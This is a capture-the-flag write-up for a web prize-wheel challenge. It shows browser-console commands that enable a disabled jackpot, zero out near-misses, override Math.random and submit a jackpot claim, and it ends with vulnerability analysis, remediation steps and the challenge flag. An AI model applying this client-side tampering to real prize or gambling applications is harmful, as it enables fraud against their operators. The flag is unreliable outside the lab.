\# 🎰 Spin Your Luck — Client-Side Logic Manipulation



\*\*Challenge:\*\* Spin Your Luck  

\*\*Category:\*\* Web Exploitation  

\*\*Difficulty:\*\* Easy (100 points)  

\*\*Status:\*\* SOLVED ✅



\## Flag



```text

HQ11{e655c7247d9e847fc21a1bc5850e2120}

```



\## Challenge Overview



The challenge presented a web-based prize wheel with unlimited spins. The objective was to win the GRAND JACKPOT and retrieve the flag.



The application used weighted randomness to determine prize outcomes. Inspecting its JavaScript implementation revealed that the prize-selection logic and game configuration were exposed to the client.



\## Reconnaissance



Opened the challenge in a browser inside a Kali Linux VM.



\- Inspected the Network tab in Developer Tools.

\- Found no relevant XHR requests during ordinary spins.

\- Identified `wheel.js` in the application source.



\## Source Code Analysis



The following configuration was particularly interesting:



```javascript

const WHEEL\_CONFIG = {

&#x20;   jackpotEnabled: false,

&#x20;   nearMissProbability: 0.5,

&#x20;   spinDurationMs: 4700,

&#x20;   minExtraTurns: 6

};

```



The jackpot was disabled by default.



The prize-selection function contained:



```javascript

const pool = config.jackpotEnabled

&#x20;   ? segments.slice()

&#x20;   : segments.filter((seg) => !seg.isJackpot);

```



When the jackpot was disabled, it was excluded from the available prize pool.



However, the application exposed its configuration globally:



```javascript

window.WHEEL\_CONFIG = WHEEL\_CONFIG;

window.WHEEL\_SEGMENTS = WHEEL\_SEGMENTS;

window.selectSpinOutcome = selectSpinOutcome;

```



This made it possible to manipulate the game directly through the browser console.



\## Exploitation



\### Step 1 — Enable the jackpot



```javascript

window.WHEEL\_CONFIG.jackpotEnabled = true;

```



\### Step 2 — Disable scripted near-misses



```javascript

window.WHEEL\_CONFIG.nearMissProbability = 0;

```



\### Step 3 — Verify the configuration



```javascript

console.table(window.WHEEL\_CONFIG);

```



The modified configuration showed:



```text

jackpotEnabled          true

nearMissProbability     0

```



\### Step 4 — Test the outcome-selection function



```javascript

window.selectSpinOutcome(

&#x20;   0.99,

&#x20;   0,

&#x20;   window.WHEEL\_CONFIG,

&#x20;   window.WHEEL\_SEGMENTS

);

```



The function returned:



```text

segmentIndex: 7

segment.id: GRAND\_JACKPOT

isNearMiss: false

```



This confirmed that the jackpot was now selectable.



\### Step 5 — Override randomness



Preserved the original random function and replaced it:



```javascript

window.\_\_originalRandom = Math.random;

Math.random = () => 0.99;

```



This forced the wheel's random-number generation to return `0.99`.



With the jackpot enabled and near-misses disabled, the weighted selection consistently chose GRAND JACKPOT.



\### Step 6 — Claim the jackpot



Clicked \*\*SPIN THE WHEEL\*\*.



The application landed on GRAND JACKPOT and automatically triggered its claim function.



Two backend requests were made:



```http

POST /api/spins

```



This generated a spin ID.



Then:



```http

POST /api/claim-jackpot

Content-Type: application/json

```



With the following payload:



```json

{

&#x20;   "spinId": "<received-spin-id>",

&#x20;   "segmentId": "GRAND\_JACKPOT"

}

```



The claim was accepted, and the application displayed the flag.



\## Flag Obtained



```text

HQ11{e655c7247d9e847fc21a1bc5850e2120}

```



\## Vulnerability Analysis



The challenge demonstrated several weaknesses:



1\. \*\*Client-side configuration exposure:\*\* Game settings were accessible through global JavaScript variables.

2\. \*\*Client-side prize selection:\*\* The browser controlled the outcome-selection process.

3\. \*\*Predictable randomness:\*\* `Math.random()` could be overridden through Developer Tools.

4\. \*\*Insufficient server-side validation:\*\* The manipulated jackpot claim was accepted.



\## Remediation



\- Move prize selection entirely to the backend.

\- Keep jackpot availability and prize weights server-side.

\- Use a cryptographically secure random number generator on the server.

\- Generate and store authoritative spin outcomes server-side.

\- Associate spin IDs with their actual outcomes.

\- Validate claims against stored spin records.

\- Reject manipulated, replayed, or invalid claims.



\## Conclusion



By inspecting `wheel.js`, identifying the exposed configuration, enabling the jackpot, disabling scripted near-misses, and overriding `Math.random()`, I successfully manipulated the wheel into selecting GRAND JACKPOT.



The application accepted the claim and returned the flag.



\*\*Result: SOLVED ✅\*\*

